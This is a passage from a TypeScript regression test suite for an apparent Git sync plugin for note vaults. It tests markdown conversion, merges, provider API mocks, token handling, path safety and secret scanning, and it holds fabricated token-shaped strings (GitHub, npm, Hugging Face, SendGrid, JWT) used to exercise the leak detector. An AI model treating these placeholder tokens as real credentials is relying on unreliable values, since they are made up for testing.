			const healed = healPersistedData({
				settings: {
					mappings: [
						{
							id: 'm1',
							label: 'Secret Vault',
							enabled: true,
							encryption: { enabled: 'true', secretKeyId: 'k1', saltBase64: 'abc=' },
							privacyGate: { allowedRuleIds: ['  aws-access-key  '] },
							targets: [{ id: 't1', owner: 'o', repo: 'r' }],
						},
					],
				},
				targetStates: {
					t1: { targetId: 't-wrong', lastCommitSha: 's', lastSyncedAt: null, lastError: null, files: {} },
				},
			});
			expect(healed.settings.mappings[0]?.enabled).toBe(false);
			expect(healed.settings.mappings[0]?.encryption.enabled).toBe(true);
			expect(healed.settings.mappings[0]?.privacyGate.allowedRuleIds).toEqual(['aws-access-key']);
			expect(healed.targetStates['t1']?.targetId).toBe('t1');
			expect(healed.recentLogs.some((l) => l.level === 'warn' && l.message.includes('encryption.enabled'))).toBe(true);
		}

		// a2-M1, a2-L1, a2-N1: whole-line/leading/trailing single-line comments, multi-line quote comment, first-line-only callouts, no cross-line wikilinks
		{
			const outPara = transformMarkdownOutbound('para\n%%c%%\n    text [[x]]', {
				profile: 'github-commonmark',
				noteRelativePath: 'n.md',
				assetRemoteDir: 'assets',
			});
			expect(outPara.content).toBe('para\n    text [x](x.md)');

			const outSetext = transformMarkdownOutbound('Term\n%%c%%\n===', {
				profile: 'github-commonmark',
				noteRelativePath: 'n.md',
				assetRemoteDir: 'assets',
			});
			expect(outSetext.content).toBe('Term\n===');

			const outQuoteSingle = transformMarkdownOutbound('> a\n> %%c%%\n> b', {
				profile: 'github-commonmark',
				noteRelativePath: 'n.md',
				assetRemoteDir: 'assets',
			});
			expect(outQuoteSingle.content).toBe('> a\n> b');

			const outQuoteMulti = transformMarkdownOutbound('> a\n> %%multi\n> end%%\n> b', {
				profile: 'github-commonmark',
				noteRelativePath: 'n.md',
				assetRemoteDir: 'assets',
			});
			expect(outQuoteMulti.content).toBe('> a\n> b');

			const outTrailing = transformMarkdownOutbound('text  %%c%%', {
				profile: 'github-commonmark',
				noteRelativePath: 'n.md',
				assetRemoteDir: 'assets',
			});
			expect(outTrailing.content).toBe('text');

			const outLeading = transformMarkdownOutbound('%%c%%    text', {
				profile: 'github-commonmark',
				noteRelativePath: 'n.md',
				assetRemoteDir: 'assets',
			});
			expect(outLeading.content).toBe('text');

			const outCallout = transformMarkdownOutbound('> Text\n> [!note] Title', {
				profile: 'github-commonmark',
				noteRelativePath: 'n.md',
				assetRemoteDir: 'assets',
			});
			expect(outCallout.content).toBe('> Text\n> [!note] Title');

			const outCrossLineLink = transformMarkdownOutbound('[[a\nb]]', {
				profile: 'github-commonmark',
				noteRelativePath: 'n.md',
				assetRemoteDir: 'assets',
			});
			expect(outCrossLineLink.content).toBe('[[a\nb]]');
			expect(outCrossLineLink.rewrittenLinks).toBe(0);
		}

		// a2-L2 & a2-N2: inline escaping without breaking $100 or double-escaping $=, surrogate pair truncation safety
		{
			expect(escapeInlineMarkdownText('Add #include __init__ ~~old~~ $$x$$ $=dv.pages() $100')).toBe(
				'Add \\#include \\_\\_init\\_\\_ \\~\\~old\\~\\~ \\$$x\\$$ \\$=dv.pages() $100',
			);
			const withEmoji = `${'a'.repeat(199_999)}😀tail`;
			const san = sanitizeUntrustedRemoteMarkdown(withEmoji);
			const lastCodeBeforeNotice = san.slice(0, san.indexOf('\n\n_[Remote content truncated')).slice(-1).charCodeAt(0);
			expect(lastCodeBeforeNotice < 0xd800 || lastCodeBeforeNotice > 0xdbff).toBe(true);
		}

		// a2-L3 & a2-L4: empty-to-terminated diff and clean 3-way conflict markers without spurious blank lines
		{
			expect(computeLineDiff('', 'a\n').additions).toBe(1);
			const merged = mergeThreeWay('', 'a\n', 'b\n');
			expect(merged.clean).toBe(false);
			expect(merged.mergedText).toBe('<<<<<<< LOCAL\na\n=======\nb\n>>>>>>> REMOTE\n');
			expect(merged.conflicts[0]?.localLines).toEqual(['a']);
			expect(merged.conflicts[0]?.remoteLines).toEqual(['b']);
		}

		// b1c-H1, b1c-L7, b1c-N6: non-UTF-8 secret scanning, new secret rules, bounded O(N) long-line scan past 16 KiB
		{
			const fakeGh = `ghp_${'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8'}`;
			const utf16Bytes = new Uint8Array(Buffer.from(`token=${fakeGh}\n`, 'utf16le'));
			const utf16Text = decodeFallbackSecretScanText('api.txt', utf16Bytes);
			expect(utf16Text).toContain(fakeGh);

			const latin1Bytes = new Uint8Array([0x6b, 0x3d, 0x67, 0x68, 0x70, 0x5f, ...Buffer.from('A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8'), 0xe4]);
			const latin1Text = decodeFallbackSecretScanText('.env', latin1Bytes);
			expect(latin1Text).toContain(fakeGh);

			const plan = planSync({
				mappingId: 'm1',
				targetId: 't1',
				targetLabel: 'o/r@main',
				direction: 'push-only',
				localFolderExists: true,
				baseCommitSha: null,
				remoteCommitSha: null,
				baseFiles: {},
				localFiles: {
					'api.txt': { path: 'api.txt', sha: 's1', byteLength: utf16Bytes.byteLength, secretScanText: utf16Text },
				},
				remoteFiles: {},
				privacyGate: DEFAULT_PRIVACY_GATE,
			});
			expect(plan.operations[0]?.kind).toBe('blocked-by-secret');

			// Control: PNG magic header skipped by fallback decoder
			expect(decodeFallbackSecretScanText('img.bin', new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a]))).toBeUndefined();

			const fakeNpm = `npm_${'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8'}`;
			const fakeHf = `hf_${'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8'}`;
			const fakeSg = `SG.${'A1b2C3d4E5f6G7h8'}.${'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6'}`;
			const fakeJwt = `eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.${'A1b2C3d4E5f6G7h8'}`;
			expect(scanForSecrets('s.md', fakeNpm).some((f) => f.ruleId === 'npm-token')).toBe(true);
			expect(scanForSecrets('s.md', fakeHf).some((f) => f.ruleId === 'huggingface-token')).toBe(true);
			expect(scanForSecrets('s.md', fakeSg).some((f) => f.ruleId === 'sendgrid-key')).toBe(true);
			expect(scanForSecrets('s.md', fakeJwt).some((f) => f.ruleId === 'jwt-token')).toBe(true);

			const t0 = Date.now();
			const longLineFindings = scanForSecrets('big.txt', `${'_'.repeat(40_000)} ${fakeGh}`);
			expect(Date.now() - t0).toBeLessThan(1000);
			expect(longLineFindings.some((f) => f.ruleId === 'github-pat')).toBe(true);
		}

		// b1c-M2, b1c-L3, b1c-L4, b1c-L8, b1c-M3, b1c-N5, b2-L9: issue orphan start marker, frontmatter comments/blanks, >80 dot, 403 skip, corrupt v2 snapshot, ignore EOLs, root anchor
		{
			const issueObj: RemoteIssue = {
				number: 12,
				title: 'Orphan test',
				body: 'Remote body',
				state: 'open',
				labels: [],
				url: 'https://github.com/o/r/issues/12',
				author: 'alice',
				updatedAt: '2026-12-25T00:00:00Z',
			};
			const existing = [
				'---',
				'gitweave_issue: 12',
				'issue_state: open',
				'# user comment',
				'notes: |',
				'  line 1',
				'',
				'  line 2',
				'---',
				'',
				'<!-- gitweave:issue-start -->',
				'My precious manual notes',
			].join('\n');
			const m1 = mergeIssueNotePreservingUserContent(existing, issueObj, 'o/r');
			expect(m1).toContain('# user comment');
			expect(m1).toContain('  line 1\n\n  line 2');
			expect(m1).toContain('My precious manual notes');
			const m2 = mergeIssueNotePreservingUserContent(m1, { ...issueObj, body: 'Updated body' }, 'o/r');
			expect(m2).toContain('My precious manual notes');
			expect(m2).toContain('Updated body');

			const longDotFolder = buildIssueRepoFolder('Notes', 'org', `${'a'.repeat(79)}.rest`);
			expect(longDotFolder.endsWith('.')).toBe(false);

			const iVault = new MemoryVault();
			await iVault.ensureFolder('Notes');
			const iProv = new MockProvider();
			const { mapping, target } = makeMapping();
			const folder = buildIssueRepoFolder('Notes', target.owner, target.repo);
			await iVault.ensureFolder(folder);
			await iVault.writeBinary(
				`${folder}/issue-1-first.md`,
				utf8ToBytes(
					formatIssueNoteMarkdown(
						{ number: 1, title: 'First', body: 'b', state: 'closed', labels: [], url: 'https://x/1', author: 'a', updatedAt: '' },
						`${target.owner}/${target.repo}`,
					).replace('issue_state: closed', 'issue_state: open'),
				),
			);
			iProv.listIssues = () =>
				Promise.resolve([
					{ number: 1, title: 'First', body: 'b', state: 'closed', labels: [], url: 'https://x/1', author: 'a', updatedAt: '' },
					{ number: 2, title: 'Second', body: 'b2', state: 'open', labels: [], url: 'https://x/2', author: 'a', updatedAt: '' },
				]);
			iProv.updateIssueState = () => Promise.reject(new Error('403 Forbidden'));
			const iRes = await syncRepositoryIssues({ vault: iVault, provider: iProv, mapping, target });
			expect(iRes.skipped).toBe(1);
			expect(iRes.imported).toBe(1);

			// Corrupt v2 manifest restores from files/ without creating Notes/files/a.md
			const snapVault = new MemoryVault();
			await snapVault.writeBinary('Notes/a.md', utf8ToBytes('orig'));
			const snapDir = await createPreApplySnapshot(snapVault, 'corrupt-v2', 'Notes', ['a.md'], '2026-12-25T00:00:00Z');
			await snapVault.writeBinary(`${snapDir}/manifest.json`, utf8ToBytes('{broken'));
			await snapVault.writeBinary('Notes/a.md', utf8ToBytes('changed'));
			await restoreSnapshot(snapVault, snapDir, 'Notes');
			expect(snapVault.fileExists('Notes/files/a.md')).toBe(false);
			expect(bytesToUtf8(await snapVault.readBinary('Notes/a.recovered.md'))).toBe('orig');

			// appendIgnoreRule preserves mixed EOLs & trailing whitespace lines
			const igVault = new MemoryVault();
			await igVault.ensureFolder('Notes');
			const mixedIgnore = 'a.txt\r\n   \nb.txt\n';
			await igVault.writeBinary('Notes/gitweave.ignore', utf8ToBytes(mixedIgnore));
			await appendIgnoreRule(igVault, 'Notes', '/video.mp4');
			expect(bytesToUtf8(await igVault.readBinary('Notes/gitweave.ignore'))).toBe(`${mixedIgnore}/video.mp4\r\n`);
			expect(matchesGlob('video.mp4', '/video.mp4')).toBe(true);
			expect(matchesGlob('Sub/video.mp4', '/video.mp4')).toBe(false);
		}

		// c-M1, c-M2, c-L1, c-L2, c-L4, c-L5, c-L6, c-N1, c-N3: provider hardening
		{
			const validBytes = utf8ToBytes('hello');
			const validSha = await gitBlobSha1Hex(validBytes);
			const sha256Base = 'a'.repeat(64);
			let capturedGlBody = '';
			const gl = new GitLabProvider({
				apiBaseUrl: 'https://gitlab.com/api/v4',
				token: 'tok',
				sleep: noSleep,
				transport: (req: RequestUrlParam) => {
					if (req.url.includes('/repository/branches/main')) {
						return Promise.resolve(jsonResponse(200, { name: 'main', commit: { id: sha256Base } }));
					}
					if (req.url.includes('/repository/branches/missing')) {
						return Promise.resolve(jsonResponse(404, { message: '404 Branch Not Found' }));
					}
					if (req.url.endsWith('/projects/o%2Fnonempty')) {
						return Promise.resolve(jsonResponse(200, { path: 'nonempty', path_with_namespace: 'o/nonempty', default_branch: 'main', visibility: 'private', empty_repo: false, namespace: { full_path: 'o' } }));
					}
					if (req.url.endsWith('/projects/o%2Fghost')) {
						return Promise.resolve(jsonResponse(404, { message: '404 Project Not Found' }));
					}
					if (req.method === 'POST' && req.url.endsWith('/repository/commits')) {
						capturedGlBody = typeof req.body === 'string' ? req.body : '';
						return Promise.resolve(jsonResponse(201, { id: 'c-new', parent_ids: [sha256Base] }));
					}
					if (req.url.includes(`/repository/blobs/${validSha}/raw`)) {
						return Promise.resolve({ status: 200, headers: {}, text: 'bad', json: null, arrayBuffer: new Uint8Array(utf8ToBytes('bad')).buffer });
					}
					if (req.url.includes('/repository/compare')) {
						return Promise.resolve(jsonResponse(200, { commits: [{ id: 'c1', title: 't' }], compare_timeout: true }));
					}
					if (req.url.includes('/repository/commits?')) {
						return Promise.resolve(jsonResponse(200, { error: 'bad' }));
					}
					return Promise.reject(new Error(`Unexpected GitLab call: ${req.method} ${req.url}`));
				},
			});
			await expect(gl.getBranchHeadTree('o', 'ghost', 'missing')).rejects.toThrow(/404/);
			expect((await gl.getBranchHeadTree('o', 'nonempty', 'missing')).isEmptyRepo).toBe(false);
			await expect(gl.readBlob('o', 'r', validSha)).rejects.toThrow(/integrity check failed/i);
			expect((await gl.compareCommits('o', 'r', 'a', 'b', { verifySignatures: false })).status).toBe('unknown');
			await expect(gl.listFileHistory('o', 'r', 'main', 'a.md', 500)).rejects.toThrow(/malformed/i);
			await gl.commitAtomicBatch({
				owner: 'o',
				repo: 'r',
				baseBranch: 'main',
				targetBranch: 'main',
				createBranchIfMissing: false,
				baseCommitSha: sha256Base,
				baseTreeSha: sha256Base,
				message: 'mode test',
				changes: [
					{ operation: 'create', path: 'run.sh', content: utf8ToBytes('#!/bin/sh\n'), mode: '100755' },
					{ operation: 'rename', path: 'run2.sh', previousPath: 'old.sh', content: utf8ToBytes('#!/bin/sh\n'), mode: '100755' },
				],
			});
			const glParsed = JSON.parse(capturedGlBody) as { actions: Array<{ action: string; execute_filemode?: boolean; last_commit_id?: string }> };
			expect(glParsed.actions[0]?.execute_filemode).toBe(true);
			expect(glParsed.actions[1]?.execute_filemode).toBe(true);
			expect(glParsed.actions[1]?.last_commit_id).toBe(sha256Base);

			const fj = new ForgejoProvider({
				apiBaseUrl: 'https://git.example.com/api/v1',
				token: 'tok',
				sleep: noSleep,
				transport: (req: RequestUrlParam) => {
					if (req.method === 'GET' && req.url.includes('/branches/main')) {
						return Promise.resolve(jsonResponse(200, { name: 'main', commit: { id: 'b1' } }));
					}
					if (req.method === 'POST' && req.url.endsWith('/contents')) {
						return Promise.resolve(jsonResponse(404, { message: 'branch not found' }));
					}
					if (req.url.includes('/compare/')) {
						return Promise.resolve(jsonResponse(200, { commits: [{ sha: 'c1', html_url: '', commit: { message: 'm' } }], total_commits: 5 }));
					}
					return Promise.reject(new Error(`Unexpected Forgejo call: ${req.method} ${req.url}`));
				},
			});
			await expect(
				fj.commitAtomicBatch({
					owner: 'o',
					repo: 'r',
					baseBranch: 'main',
					targetBranch: 'main',
					createBranchIfMissing: false,
					baseCommitSha: 'b1',
					baseTreeSha: 'b1',
					message: 'exec bit is dropped, the file is still sent',
					changes: [{ operation: 'create', path: 'run.sh', content: utf8ToBytes('#!/bin/sh\n'), mode: '100755' }],
				}),
			).rejects.toThrow(/branch not found/);
			await expect(
				fj.commitAtomicBatch({
					owner: 'o',
					repo: 'r',
					baseBranch: 'main',
					targetBranch: 'main',
					createBranchIfMissing: false,
					baseCommitSha: 'b1',
					baseTreeSha: 'b1',
					message: 'domain 404',
					changes: [{ operation: 'create', path: 'a.md', content: utf8ToBytes('a') }],
				}),
			).rejects.toThrow(/HTTP 404/);
			expect((await fj.compareCommits('o', 'r', 'a', 'b')).status).toBe('unknown');

			const gh404 = new GitHubProvider({
				apiBaseUrl: 'https://api.github.com',
				token: 'tok',
				sleep: noSleep,
				transport: () => Promise.resolve(jsonResponse(404, { message: 'Not Found' })),
			});
			await expect(gh404.getBranchHeadTree('o', 'ghost', 'main')).rejects.toThrow(/404/);
		}
	});
});

describe('v0.1.1 Stage A round 3 review regressions', () => {
	const makeE2eePair = () =>
		makeMapping({
			encryption: {
				...DEFAULT_ENCRYPTION,
				enabled: true,
				secretKeyId: 'k',
				saltBase64: Buffer.from(new Uint8Array(16).fill(7)).toString('base64'),
				kdfIterations: 100000,
			},
		});
	const makeRun = (
		pair: ReturnType<typeof makeMapping>,
		provider: MockProvider,
		vault: MemoryVault,
	): { engine: GitWeaveSyncEngine; data: () => ReturnType<typeof createDefaultPersistedData>; set: (next: ReturnType<typeof createDefaultPersistedData>) => void } => {
		let persisted = createDefaultPersistedData();
		persisted = { ...persisted, settings: { ...persisted.settings, mappings: [pair.mapping] } };
		const engine = new GitWeaveSyncEngine({
			vault,
			getProvider: () => Promise.resolve(provider),
			getE2eePassphrase: () => Promise.resolve('correct horse'),
			getPersistedData: () => persisted,
			savePersistedData: (next) => {
				persisted = next;
				return Promise.resolve();
			},
		});
		return {
			engine,
			data: () => persisted,
			set: (next) => {
				persisted = next;
			},
		};
	};

	describe('accounts and settings', () => {
		const makePlugin = (account: ProviderAccount, secrets: Map<string, string>) => {
			const plugin = Object.create(GitWeavePlugin.prototype) as GitWeavePlugin;
			const base = createDefaultPersistedData();
			const persisted = { ...base, settings: { ...base.settings, accounts: [account] } };
			Object.assign(plugin, {
				settings: persisted.settings,
				persisted,
				persistedSaveQueue: Promise.resolve(),
				isUnloaded: false,
				saveData: () => Promise.resolve(),
				updateStatusBar: () => undefined,
				refreshOpenSourceControlViews: () => undefined,
				closeOrphanedTargetModals: () => undefined,
				targetProblems: new Map(),
				app: { secretStorage: { setSecret: (id: string, value: string) => secrets.set(id, value) } },
			});
			return plugin;
		};
		const account: ProviderAccount = {
			id: 'acct-1',
			kind: 'github',
			label: 'GitHub',
			apiBaseUrl: 'https://api.github.com',
			secretKeyId: 'gitweave-token-acct-1',
			allowInsecureLocalhost: false,
		};

		it('a1a-1: refuses to carry a stored token over to another host or provider', async () => {
			const secrets = new Map([['gitweave-token-acct-1', 'old-pat']]);
			const plugin = makePlugin(account, secrets);
			await expect(plugin.saveAccount({ ...account, apiBaseUrl: 'https://git.example.org/api/v1' }, '')).rejects.toThrow(
				/access token for the new host/,
			);
			await expect(plugin.saveAccount({ ...account, kind: 'gitlab' }, '')).rejects.toThrow(/access token/);
			expect(plugin.settings.accounts[0]).toEqual(account);

			await plugin.saveAccount({ ...account, label: 'Renamed' }, '');
			expect(plugin.settings.accounts[0]?.label).toBe('Renamed');
			await plugin.saveAccount({ ...account, apiBaseUrl: 'https://git.example.org/api/v1' }, 'new-pat');
			expect(plugin.settings.accounts[0]?.apiBaseUrl).toBe('https://git.example.org/api/v1');
			const savedKeyId = plugin.settings.accounts[0]?.secretKeyId ?? '';
			expect(savedKeyId).not.toBe('gitweave-token-acct-1');
			expect(secrets.get(savedKeyId)).toBe('new-pat');
			expect(secrets.get('gitweave-token-acct-1')).toBe('');
		});

		it('a1a-3: rejects an invalid API URL in the settings host API', async () => {
			const plugin = makePlugin(account, new Map());
			await expect(plugin.saveAccount({ ...account, apiBaseUrl: 'http://git.example.org' }, 'pat')).rejects.toThrow();
			expect(plugin.settings.accounts[0]).toEqual(account);
		});

		it('a1a-2: gives duplicate accounts and colliding encryption keys their own secret IDs', () => {
			const healed = healSettings({
				accounts: [
					{ id: 'acct-a', kind: 'github', secretKeyId: 'gitweave-token-acct-a' },
					{ id: 'acct-a', kind: 'forgejo', apiBaseUrl: 'https://git.example.org/api/v1', secretKeyId: 'gitweave-token-acct-a' },
					{ id: 'acct-b', kind: 'gitlab', secretKeyId: 'gitweave-token-acct-a' },
					{ id: 'acct-c', kind: 'gitlab', secretKeyId: 'custom-key' },
				],
				mappings: [
					{ id: 'm1', targets: [], encryption: { enabled: true, secretKeyId: 'custom-key' } },
					{ id: 'm2', targets: [], encryption: { enabled: true, secretKeyId: 'my-passphrase' } },
				],
			});
			const ids = healed.accounts.map((a) => a.secretKeyId);
			expect(ids).toEqual(['gitweave-token-acct-a', 'gitweave-token-acct-a-2', 'gitweave-token-acct-b', 'custom-key']);
			expect(healed.mappings.map((m) => m.encryption.secretKeyId)).toEqual(['gitweave-e2ee-m1', 'my-passphrase']);
			expect(healSettings(healed).accounts.map((a) => a.secretKeyId)).toEqual(ids);
		});
	});

	describe('paths, encoding, encryption, text and changelog', () => {
		it('a1b-F1: rejects every reserved Windows device name, with or without padding', () => {
			for (const name of ['COM0.md', 'lpt0', 'COM\u00b9.md', 'LPT\u00b3', 'nul .md', 'CONIN$', 'conout$.txt']) {
				expect(isSafeRelativePath(`notes/${name}`)).toBe(false);
			}
			for (const name of ['COM10.md', 'console.md', 'null.md', ' Inbox.md']) {
				expect(isSafeRelativePath(`notes/${name}`)).toBe(true);
			}
		});

		it('a1b-F2 & F8: skips own encryption envelopes and known binary types in the secret-scan fallback', async () => {
			const envelope = await encryptWithPassphrase(utf8ToBytes('secret'), 'a.md', 'pw', undefined, 100000);
			expect(decodeFallbackSecretScanText('a.md', envelope)).toBeUndefined();
			const utf16 = new Uint8Array([0xff, 0xfe, 0x61, 0x00, 0x62, 0x00]);
			expect(decodeFallbackSecretScanText('song.mp3', utf16)).toBeUndefined();
			expect(decodeFallbackSecretScanText('notes.txt', utf16)).toContain('ab');
		});

		it('a1b-F3: reports an invalid configured salt instead of silently replacing it', async () => {
			const short = Buffer.from('short').toString('base64');
			await expect(encryptWithPassphrase(utf8ToBytes('x'), 'a.md', 'pw', short, 100000)).rejects.toThrow(
				/Invalid configured encryption salt/,
			);
			const out = await encryptWithPassphrase(utf8ToBytes('x'), 'a.md', 'pw', undefined, 100000);
			expect(bytesToUtf8(await decryptWithPassphrase(out, 'a.md', 'pw', short, 100000))).toBe('x');
		});

		it('a1b-F4: folder patterns match only what is inside the folder', () => {
			for (const pattern of ['/build/', '/build/**']) {
				expect(matchesGlob('build', pattern)).toBe(false);
				expect(matchesGlob('build/a.md', pattern)).toBe(true);
				expect(matchesGlob('build/x/a.md', pattern)).toBe(true);
			}
			expect(matchesGlob('docs/build', 'docs/build/')).toBe(false);
			expect(matchesGlob('docs/build/a.md', 'docs/build/')).toBe(true);
			expect(matchesGlob('any/where.md', '**')).toBe(true);
			expect(matchesGlob('a.md', '**/*.md')).toBe(true);
		});

		it('a1b-F5: keeps notes apart whose names differ only in a leading space', async () => {
			expect(normalizePosixPath('notes/ Inbox.md')).toBe('notes/ Inbox.md');
			expect(stripPrefix('notes/ Inbox.md', 'notes')).toBe(' Inbox.md');
			const pair = makeMapping({}, { remotePath: 'notes' });
			const provider = new MockProvider();
			await provider.seedRemoteFile('main', 'notes/ Inbox.md', 'spaced');
			await provider.seedRemoteFile('main', 'notes/Inbox.md', 'plain');
			const vault = new MemoryVault();
			await vault.ensureFolder('Notes');
			const { engine } = makeRun(pair, provider, vault);
			expect((await engine.executeSync(pair.mapping, pair.target)).status).toBe('synced');
			expect(bytesToUtf8(await vault.readBinary('Notes/ Inbox.md'))).toBe('spaced');
			expect(bytesToUtf8(await vault.readBinary('Notes/Inbox.md'))).toBe('plain');

			const snapDir = await createPreApplySnapshot(vault, 'space', 'Notes', [' Inbox.md'], '2026-12-25T00:00:00Z');
			expect(vault.fileExists(`${snapDir}/files/ Inbox.md`)).toBe(true);

			const linked = transformMarkdownOutbound('[[ Note ]] and [[ Sub/Note #Head]]\n', {
				profile: 'github-commonmark',
				noteRelativePath: 'a.md',
				assetRemoteDir: 'assets',
			});
			expect(linked.content).toContain('[Note](Note.md)');
			expect(linked.content).toContain('(Sub/Note.md#head)');
		});

		it('a1b-F6, F7 & F10: changelog notes are unique per target, say when they are cut, and follow the locale', async () => {
			const provider = new MockProvider();
			const commit = (n: number): BranchCommitDetail => ({
				sha: `sha-${n}`,
				shortSha: `sha-${n}`,
				message: '',
				authorName: 'A',
				dateIso: '2026-12-24T08:00:00Z',
				url: '',
				verified: true,
				files: [{ path: `n${n}.md`, status: 'added' }],
			});
			provider.recentCommits = Array.from({ length: 25 }, (_, i) => commit(i));
			const vault = new MemoryVault();
			const now = new Date('2026-12-24T09:30:00.000Z');
			const generate = (label: string, targetId: string, locale: 'en' | 'de') => {
				const pair = makeMapping({ label }, { id: targetId });
				return generateVaultChangelogNote({ vault, provider, ...pair, windowDays: 30, now, locale });
			};
			const first = await generate('\u65e5\u672c\u8a9e', 'tgt-a', 'en');
			const second = await generate('\u4ed5\u4e8b', 'tgt-b', 'de');
			expect(first.filePath).not.toBe(second.filePath);
			const english = bytesToUtf8(await vault.readBinary(first.filePath));
			expect(english).toContain('Only the newest 25 commits are listed.');
			expect(english).toContain('## Created');
			const german = bytesToUtf8(await vault.readBinary(second.filePath));
			expect(german).toContain('Nur die neuesten 25 Commits');
			expect(german).toContain('## Erstellt');
			expect(german).toContain('Keine Commit-Nachricht');
			expect(german).toContain('gitweave_changelog: true');

			provider.recentCommits = [commit(1)];
			const third = await generate('Short', 'tgt-c', 'en');
			expect(bytesToUtf8(await vault.readBinary(third.filePath))).not.toContain('Only the newest');
		});

		it('a1b-F9: never substitutes placeholders that come from a value', () => {
			expect(translate('en', 'noticeFolderRenamed', { oldPath: '{{newPath}}', newPath: 'B' })).toContain('{{newPath}}');
		});

		it('a2-F1: converts a callout that closes a list and opens a quote at the same depth', () => {
			const options = { profile: 'github-commonmark' as const, noteRelativePath: 'a.md', assetRemoteDir: 'assets' };
			for (const gap of ['\n\n', '\n']) {
				expect(transformMarkdownOutbound(`- item${gap}> [!tip] Title\n`, options).content).toBe(
					`- item${gap}> [!TIP]\n> **Title**\n`,
				);
			}
			expect(transformMarkdownOutbound('> text\n> [!tip] Title\n', options).content).toBe('> text\n> [!tip] Title\n');
		});

		it('a2-F2: counts only links and embeds that were rewritten', () => {
			const result = transformMarkdownOutbound('![[#]] [[#!!!]] [[Real]] ![[pic.png]]\n', {
				profile: 'github-commonmark',
				noteRelativePath: 'a.md',
				assetRemoteDir: 'assets',
			});
			expect(result.rewrittenLinks).toBe(1);
			expect(result.rewrittenEmbeds).toBe(1);
		});

		it('b1c-2: reports a secret on a very long line once and never misses it', () => {
			const token = `ghp_${'aB3dE6gH9jK2mN5pQ8sT1vW4xY7zA0cF3hJ6'}`;
			for (let start = 15860; start <= 16400; start += 4) {
				const findings = scanForSecrets('min.json', `${' '.repeat(start)}${token}${' '.repeat(9000)}`);
				expect(findings.map((f) => f.ruleId)).toHaveLength(1);
			}
			expect(scanForSecrets('min.json', `${' '.repeat(16384 - token.length)}${token}`)).toHaveLength(1);
		});
	});

	describe('sync engine', () => {
		it('b1a-M1: withholds local files below a remote symlink in both directions', async () => {
			const pair = makeMapping();
			const provider = new MockProvider();
			await provider.seedRemoteFile('main', 'keep.md', 'keep');
			await provider.seedRemoteFile('main', 'docs/tracked.md', 'tracked');
			const vault = new MemoryVault();
			await vault.ensureFolder('Notes');
			const { engine } = makeRun(pair, provider, vault);
			await engine.executeSync(pair.mapping, pair.target);

			provider.branches.get('main')?.files.delete('docs/tracked.md');
			await provider.seedRemoteFile('main', 'docs', '../elsewhere', 'remote-2', '120000');
			await vault.writeBinary('Notes/docs/new.md', utf8ToBytes('new'));
			await vault.writeBinary('Notes/docsish.md', utf8ToBytes('sibling'));
			const result = await engine.executeSync(pair.mapping, pair.target);
			expect(result.status).toBe('synced');
			expect(provider.commitCalls.flatMap((c) => c.changes.map((x) => x.path))).toEqual(['docsish.md']);
			expect(provider.branches.get('main')?.files.get('docs')?.mode).toBe('120000');
			expect(vault.trashed).toEqual([]);
			expect(vault.fileExists('Notes/docs/tracked.md')).toBe(true);
		});

		it('b1a-M1: aborts when the remote folder itself is behind a symlink', async () => {
			for (const remotePath of ['docs', 'docs/notes']) {
				const pair = makeMapping({}, { remotePath });
				const provider = new MockProvider();
				await provider.seedRemoteFile('main', 'docs', '../elsewhere', 'remote-1', '120000');
				const vault = new MemoryVault();
				await vault.writeBinary('Notes/a.md', utf8ToBytes('a'));
				const { engine } = makeRun(pair, provider, vault);
				const ctx = await engine.computeDryRun(pair.mapping, pair.target);
				expect(ctx.plan.aborted?.code).toBe('REMOTE_PATH_IS_SYMLINK');
				expect((await engine.executeSync(pair.mapping, pair.target)).status).toBe('aborted');
				expect(provider.commitCalls).toHaveLength(0);
			}
		});

		it('b1a-L1: a withheld-file hold does not block a resolution that deletes nothing remotely', async () => {
			const pair = makeMapping();
			const provider = new MockProvider();
			await provider.seedRemoteFile('main', 'gone.md', 'v1');
			const vault = new MemoryVault();
			await vault.ensureFolder('Notes');
			const { engine } = makeRun(pair, provider, vault);
			await engine.executeSync(pair.mapping, pair.target);
			provider.branches.set('main', { commitSha: 'remote-2', files: new Map() });
			await vault.writeBinary('Notes/gone.md', utf8ToBytes('local edit'));
			await vault.writeBinary('Notes/nul.md', utf8ToBytes('non-portable'));
			const result = await engine.executeSync(pair.mapping, pair.target, {
				resolvedConflicts: { 'gone.md': { kind: 'use-remote' } },
			});
			expect(result.status).toBe('synced');
			expect(vault.fileExists('Notes/gone.md')).toBe(false);
			expect(provider.commitCalls).toHaveLength(0);
		});

		it('b1a-L2: identical encrypted content on both sides is not a conflict', async () => {
			const pair = makeE2eePair();
			const provider = new MockProvider();
			const vaultA = new MemoryVault();
			const binary = new Uint8Array([1, 0, 2, 0, 3]);
			await vaultA.writeBinary('Notes/a.md', utf8ToBytes('same text'));
			await vaultA.writeBinary('Notes/b.bin', binary);
			expect((await makeRun(pair, provider, vaultA).engine.executeSync(pair.mapping, pair.target)).status).toBe('synced');

			const vaultB = new MemoryVault();
			await vaultB.writeBinary('Notes/a.md', utf8ToBytes('same text'));
			await vaultB.writeBinary('Notes/b.bin', binary);
			const b = makeRun(pair, provider, vaultB);
			const result = await b.engine.executeSync(pair.mapping, pair.target);
			expect(result.status).toBe('noop');
			expect(result.conflicts).toEqual([]);
			expect(provider.commitCalls).toHaveLength(1);
			expect((await b.engine.executeSync(pair.mapping, pair.target)).status).toBe('noop');
		});

		it('b1a-L3: PR mode with the base branch as draft branch keeps direct-mode baselines', async () => {
			const pair = makeE2eePair();
			const provider = new MockProvider();
			const vault = new MemoryVault();
			await vault.writeBinary('Notes/a.md', utf8ToBytes('one'));
			const { engine, data } = makeRun(pair, provider, vault);
			const options = { overrideBranchMode: 'pull-request' as const, draftBranchName: 'main' };
			expect((await engine.executeSync(pair.mapping, pair.target, options)).status).toBe('synced');
			expect(provider.prCallCount).toBe(0);
			const state = data().targetStates['tgt-1'];
			expect(state?.lastCommitSha).toBe('own-commit-1');
			expect(state?.files['a.md']?.remoteBlobSha).toBe(provider.branches.get('main')?.files.get('a.md')?.sha);
			expect((await engine.executeSync(pair.mapping, pair.target, options)).status).toBe('noop');
		});

